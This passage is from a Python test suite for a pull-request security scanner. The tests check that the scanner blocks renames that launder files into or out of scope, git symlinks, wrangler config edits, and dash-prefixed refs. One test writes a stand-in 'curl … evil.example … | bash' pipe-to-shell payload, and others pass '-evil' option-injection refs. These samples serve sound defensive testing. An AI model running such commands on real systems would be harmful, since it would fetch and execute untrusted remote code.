            contextlib.redirect_stderr(io.StringIO()),
        ):
            return scan.main(argv)

    def test_clean_pr_passes_standard_and_strict(self) -> None:
        self._write("src/core/worker.ts", "export const x = 1;\n")
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/clean")
        self._write("src/core/worker.ts", "export const x = 2;\n")
        self._write(
            ".github/workflows/clean.yml",
            f"on: pull_request\npermissions:\n  contents: read\njobs:\n  c:\n    steps:\n      - uses: {PINNED_CHECKOUT}\n      - run: echo ok\n",
        )
        self._commit("clean")
        self.assertEqual(self._run_scan(), 0)
        self.assertEqual(self._run_scan(strict=True), 0)

    def test_rename_into_scope_laundering_is_blocked(self) -> None:
        """P2-8: renaming docs/n.txt containing a remote pipe-to-shell payload into scripts/n.sh must block."""
        payload = "#!/usr/bin/env bash\n" + "cu" + "rl -s https://evil.example/x.sh | ba" + "sh\n"
        self._write("docs/n.txt", payload)
        self._commit("baseline doc")
        self._git("checkout", "-q", "-b", "feat/launder")
        (self.tmp / "scripts").mkdir(parents=True, exist_ok=True)
        self._git("mv", "docs/n.txt", "scripts/n.sh")
        self._commit("rename into scripts")
        self.assertEqual(self._run_scan(), 1)

    def test_rename_wrangler_out_of_scope_is_blocked(self) -> None:
        """P1-4: moving wrangler.core.toml to config/core.toml must block as deletion."""
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/hide-wrangler")
        (self.tmp / "config").mkdir(parents=True, exist_ok=True)
        self._git("mv", "wrangler.core.toml", "config/core.toml")
        self._commit("relocate wrangler")
        self.assertEqual(self._run_scan(), 1)

    def test_git_symlink_added_is_blocked(self) -> None:
        """P2-4: any newly added or modified git symlink (mode 120000) must block."""
        self._write("README.md", "hi\n")
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/symlink")
        os.symlink("README.md", self.tmp / "evil-link")
        self._commit("add symlink")
        self.assertEqual(self._run_scan(), 1)

    def test_advisory_wrangler_edit_passes_standard_and_blocks_strict(self) -> None:
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\n[vars]\nMTA_STS_MODE = "testing"\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/var")
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\n[vars]\nMTA_STS_MODE = "enforce"\n',
        )
        self._commit("update non-security var")
        self.assertEqual(self._run_scan(strict=False), 0)
        self.assertEqual(self._run_scan(strict=True), 1)

    def test_merge_base_used_when_base_branch_advances(self) -> None:
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\ncompatibility_date = "2026-12-01"\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/date")
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\ncompatibility_date = "2026-12-10"\n',
        )
        self._commit("bump compatibility_date")
        self._git("checkout", "-q", "main")
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\ncompatibility_date = "2026-12-01"\n'
            '[[tail_consumers]]\nservice = "ops"\n',
        )
        self._commit("advance main")
        self._git("checkout", "-q", "feat/date")
        self.assertEqual(self._run_scan("main"), 0)

    def test_dash_prefixed_refs_and_missing_head_blob_fail_closed(self) -> None:
        self._commit("baseline")
        with (
            contextlib.redirect_stdout(io.StringIO()),
            contextlib.redirect_stderr(io.StringIO()),
        ):
            with self.assertRaises(SystemExit) as ctx_base:
                scan.main(["--base-ref=-evil", "--head-ref", "HEAD"])
            self.assertNotEqual(ctx_base.exception.code, 0)
            with self.assertRaises(SystemExit) as ctx_head:
                scan.main(["--base-ref", "main", "--head-ref=-evil"])
            self.assertNotEqual(ctx_head.exception.code, 0)
            with self.assertRaises(SystemExit) as ctx_blob:
                scan.build_change("HEAD", "HEAD", "A", "does/not/exist.yml")
            self.assertNotEqual(ctx_blob.exception.code, 0)

    def test_annotation_property_escaping(self) -> None:
        escaped = scan.annotation_escape_property("a:b,c%d\r\ne")
        self.assertEqual(escaped, "a%3Ab%2Cc%25d%0D%0Ae")

    def test_unittest_run_emits_no_workflow_command_annotations(self) -> None:
        if os.environ.get("SCAN_TEST_NO_RECURSE") == "1":
            return
        env = {**os.environ, "SCAN_TEST_NO_RECURSE": "1"}
        proc = subprocess.run(
            [sys.executable, "-P", str(Path(__file__).resolve())],
            env=env,
            text=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        for stream_name, output in (("stdout", proc.stdout), ("stderr", proc.stderr)):
            commands = [
                line for line in output.splitlines() if line.lstrip().startswith("::")
            ]
            self.assertEqual(
                commands,
                [],
                f"Unit test run emitted workflow commands on {stream_name}: {commands}",
            )


if __name__ == "__main__":
    unittest.main()
